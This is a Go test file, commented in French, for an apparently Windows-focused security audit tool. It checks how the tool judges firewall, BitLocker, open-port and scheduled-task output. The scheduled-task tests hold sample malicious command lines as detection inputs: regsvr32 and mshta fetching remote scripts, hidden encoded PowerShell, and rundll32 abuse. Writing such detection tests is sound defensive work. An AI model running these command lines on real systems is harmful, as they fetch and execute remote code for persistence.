// Copyright (c) 2026 Terry PASSAVE. Tous droits réservés.

package checks

import (
	"strings"
	"testing"
	"unicode/utf8"

	"github.com/terrypsv/Argus/internal/model"
)

func ids(fs []model.Finding) string {
	var res []string
	for _, f := range fs {
		id := f.ID
		if f.Err != "" {
			id += "!"
		}
		res = append(res, id)
	}
	return strings.Join(res, " ")
}

// Ce que netsh affiche sur un Windows en français. L'ancien contrôle y lisait un
// pare-feu actif, parce qu'il n'y trouvait pas le mot "off".
const netshFrancais = "Paramètres Profil de domaine :\nÉtat                                  Inactif\nOk."

func TestJugerPareFeu(t *testing.T) {
	cas := map[string]struct{ sortie, attendu string }{
		"tous actifs":            {"Domain|1\r\nPrivate|1\r\nPublic|1", "FW-ON"},
		"un profil coupé":        {"Domain|1\nPrivate|1\nPublic|0", "FW-OFF"},
		"profil absent":          {"Domain|1\nPrivate|1", "FW-UNKNOWN!"},
		"état non configuré":     {"Domain|1\nPrivate|1\nPublic|2", "FW-UNKNOWN!"},
		"coupé et illisible":     {"Domain|0\nPrivate|1", "FW-OFF FW-UNKNOWN!"},
		"sortie vide":            {"", "FW-UNKNOWN!"},
		"texte traduit de netsh": {netshFrancais, "FW-UNKNOWN!"},
	}
	for nom, c := range cas {
		if got := ids(jugerPareFeu(c.sortie)); got != c.attendu {
			t.Errorf("%s : %s, attendu %s", nom, got, c.attendu)
		}
	}
}

func TestJugerBitLocker(t *testing.T) {
	cas := map[string]struct{ sortie, attendu, titre string }{
		"actif":             {"D:|0|0\nC:|1|1", "BL-ON", "actif"},
		"non chiffré":       {"C:|0|0", "BL-OFF", "non protégé par BitLocker"},
		"suspendu":          {"C:|0|1", "BL-OFF", "chiffré mais non protégé"},
		"verrouillé":        {"C:|2|", "BL-UNKNOWN!", ""},
		"autre volume seul": {"D:|1|1", "BL-UNKNOWN!", ""},
		"vide":              {"", "BL-UNKNOWN!", ""},
		"texte traduit":     {"État de la protection : Protection activée", "BL-UNKNOWN!", ""},
	}
	for nom, c := range cas {
		fs := jugerBitLocker(c.sortie, "C:")
		if got := ids(fs); got != c.attendu || !strings.Contains(fs[0].Title, c.titre) {
			t.Errorf("%s : %s %q, attendu %s %q", nom, got, fs[0].Title, c.attendu, c.titre)
		}
	}
}

func TestJugerPorts(t *testing.T) {
	fs := jugerPorts("0.0.0.0|445\r\n::|445\r\n::1|5432\r\n127.0.0.1|3389\r\n192.0.2.10|139\r\nfe80::1%12|8080\r\n::|3389")
	if got := ids(fs); got != "NET-PORT-TCP-445 NET-PORT-TCP-3389 NET-LISTEN" {
		t.Fatalf("constats = %s", got)
	}
	inventaire := strings.Join(fs[2].Evidence, "\n")
	for _, l := range []string{
		"tcp/445 (toutes interfaces)", "tcp/5432 (locale)", "tcp/3389 (locale)",
		"tcp/3389 (toutes interfaces)", "tcp/139 (une interface)", "tcp/8080 (une interface)",
	} {
		if !strings.Contains(inventaire, l) {
			t.Errorf("%q absent de l'inventaire :\n%s", l, inventaire)
		}
	}
	for _, s := range []string{"", "TCP  0.0.0.0:135  ABHÖREN", "0.0.0.0|0", "0.0.0.0|70000"} {
		if got := ids(jugerPorts(s)); got != "NET-UNKNOWN!" {
			t.Errorf("%q : %s, attendu une erreur de contrôle", s, got)
		}
	}
}

func systemeEssai() systemeWindows {
	presents := map[string]bool{
		`c:\windows\system32\pcasvc.dll`: true, `c:\windows\system32\acproxy.dll`: true,
		`c:\windows\system32\shell32.dll`: true, `c:\windows\system32\url.dll`: true,
		`c:\windows\system32\spool\drivers\color\x.dll`: true,
	}
	return systemeWindows{
		racine: `C:\Windows`,
		variable: func(n string) string {
			if strings.EqualFold(n, "localappdata") {
				return `C:\Users\Élise Martin\AppData\Local`
			}
			return ""
		},
		existe: func(p string) bool { return presents[strings.ToLower(p)] },
	}
}

func TestClasserAction(t *testing.T) {
	const (
		rien     = "rien"
		suspecte = "suspecte"
		verifier = "vérifier"
	)
	cas := []struct{ programme, arguments, attendu string }{
		// Tâches livrées par Windows, relevées sur un Windows 11 en français.
		{`%windir%\system32\rundll32.exe`, `%windir%\system32\PcaSvc.dll,PcaPatchSdbTask`, rien},
		{`%windir%\system32\rundll32.exe`, `/d acproxy.dll,PerformAutochkOperations`, rien},
		{`%SystemRoot%\System32\svchost.exe`, `-k netsvcs`, rien},
		{`powershell.exe`, `-ExecutionPolicy AllSigned -File C:\Windows\diag.ps1`, rien},
		{`C:\Program Files\Outil\outil.exe`, `--journal C:\ProgramData\Outil\outil.log`, rien},

		// rundll32 et regsvr32 détournés.
		{`rundll32.exe`, `%LOCALAPPDATA%\x.dll,Run`, suspecte},
		{`rundll32.exe`, `"C:\Users\Public\x.dll",Run`, suspecte},
		{`rundll32.exe`, `absente.dll,Run`, suspecte},
		{`rundll32.exe`, `shell32.dll,ShellExec_RunDLL C:\x.exe`, suspecte},
		{`rundll32.exe`, `url,OpenURL C:\x.hta`, suspecte},
		{`rundll32.exe`, `C:\Windows\System32\..\Temp\x.dll,Run`, suspecte},
		{`rundll32.exe`, `C:\Windows\System32\spool\drivers\color\x.dll,Run`, suspecte},
		{`rundll32.exe`, `\\192.0.2.1\partage\pcasvc.dll,Run`, suspecte},
		{`rundll32.exe`, `javascript:"\..\mshtml,RunHTMLApplication "`, suspecte},
		{`rundll32.exe`, ``, suspecte},
		{`regsvr32.exe`, `/s /n /u /i:http://192.0.2.1/x.sct scrobj.dll`, suspecte},
		{`cmd.exe`, `/c rundll32 pcasvc.dll,Run`, suspecte},

		// Interpréteurs: leur signature ne vaut pas caution.
		{`powershell.exe`, `-NoP -W Hidden -enc SQBFAFgAIAAoAE4AZQB3AC0A`, suspecte},
		{`powershell.exe`, `-e SQBFAFgAIAAoAE4AZQB3AC0A`, suspecte},
		{`cmd.exe`, `/c powershell -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0A`, suspecte},
		{`wscript.exe`, `%LOCALAPPDATA%\maj.vbs`, suspecte},
		{`mshta.exe`, `http://192.0.2.1/x.hta`, suspecte},

		// Programme en emplacement modifiable: sa signature tranche.
		{`"%LOCALAPPDATA%\Outil\maj.exe"`, `/silent`, verifier},
		{`C:\ProgramData\Outil\maj.exe`, ``, verifier},
	}
	for _, c := range cas {
		motif, programme := classerAction(actionTache{`\t`, c.programme, c.arguments}, systemeEssai())
		got := rien
		if motif != "" {
			got = suspecte
		} else if programme != "" {
			got = verifier
		}
		if got != c.attendu {
			t.Errorf("%s %s : %s (%s), attendu %s", c.programme, c.arguments, got, motif, c.attendu)
		}
	}
}

func TestJugerTaches(t *testing.T) {
	const saine = "\\Saine\tC:\\Windows\\System32\\defrag.exe\t-c"
	const locale = "\\Mise à jour\t%LOCALAPPDATA%\\Outil\\maj.exe\t"
	chemin := strings.ToLower(`C:\Users\Élise Martin\AppData\Local\Outil\maj.exe`)

	signe := func([]string) (map[string]string, bool) { return map[string]string{chemin: "Éditeur"}, true }
	nonSigne := func([]string) (map[string]string, bool) { return map[string]string{}, true }
	panne := func([]string) (map[string]string, bool) { return nil, false }

	cas := map[string]struct {
		sortie   string
		verifier func([]string) (map[string]string, bool)
		attendu  string
	}{
		"saine":                   {saine, panne, "TASK-OK"},
		"sans arguments en fin":   {saine + "\r\n\\B\tC:\\Windows\\System32\\b.exe", panne, "TASK-OK"},
		"signée":                  {saine + "\n" + locale, signe, "TASK-SIGNED TASK-OK"},
		"non signée":              {saine + "\n" + locale, nonSigne, "TASK-SUSP"},
		"vérification en panne":   {saine + "\n" + locale, panne, "TASK-UNKNOWN!"},
		"liste vide":              {"", signe, "TASK-UNKNOWN!"},
		"sortie traduite":         {"Tâche à exécuter:   C:\\x.exe", signe, "TASK-UNKNOWN!"},
		"panne et autre suspecte": {locale + "\n\\M\tmshta.exe\thttp://192.0.2.1", panne, "TASK-UNKNOWN! TASK-SUSP"},
	}
	for nom, c := range cas {
		if got := ids(jugerTaches(c.sortie, systemeEssai(), c.verifier)); got != c.attendu {
			t.Errorf("%s : %s, attendu %s", nom, got, c.attendu)
		}
	}
}

func TestTruncGardeDesCaracteresEntiers(t *testing.T) {
	const s = "Tâche planifiée à vérifier"
	for n := 0; n <= len(s); n++ {
		if got := trunc(s, n); !utf8.ValidString(got) {
			t.Errorf("trunc(%d) coupe un caractère : %q", n, got)
		}
	}
}
